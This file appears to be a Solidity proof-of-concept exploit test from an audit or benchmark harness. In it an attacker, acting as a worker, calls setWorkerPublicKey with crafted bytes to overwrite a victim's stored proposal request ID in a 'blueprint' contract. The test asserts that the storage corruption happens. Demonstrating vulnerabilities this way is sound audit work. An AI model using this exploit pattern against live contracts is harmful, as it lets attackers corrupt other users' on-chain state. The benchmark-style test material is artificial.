// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_583_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim creates a project with a proposal request.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        bytes32 beforeProposal = blueprint.getLatestProposalRequestID(victim);

        // Attacker (worker) writes a crafted public key.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(
            hex"deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef"
        );

        bytes32 afterProposal = blueprint.getLatestProposalRequestID(victim);

        // Assert storage corruption; fails if the vulnerability does not exist.
        assertTrue(beforeProposal != afterProposal, "no storage corruption");
    }
}
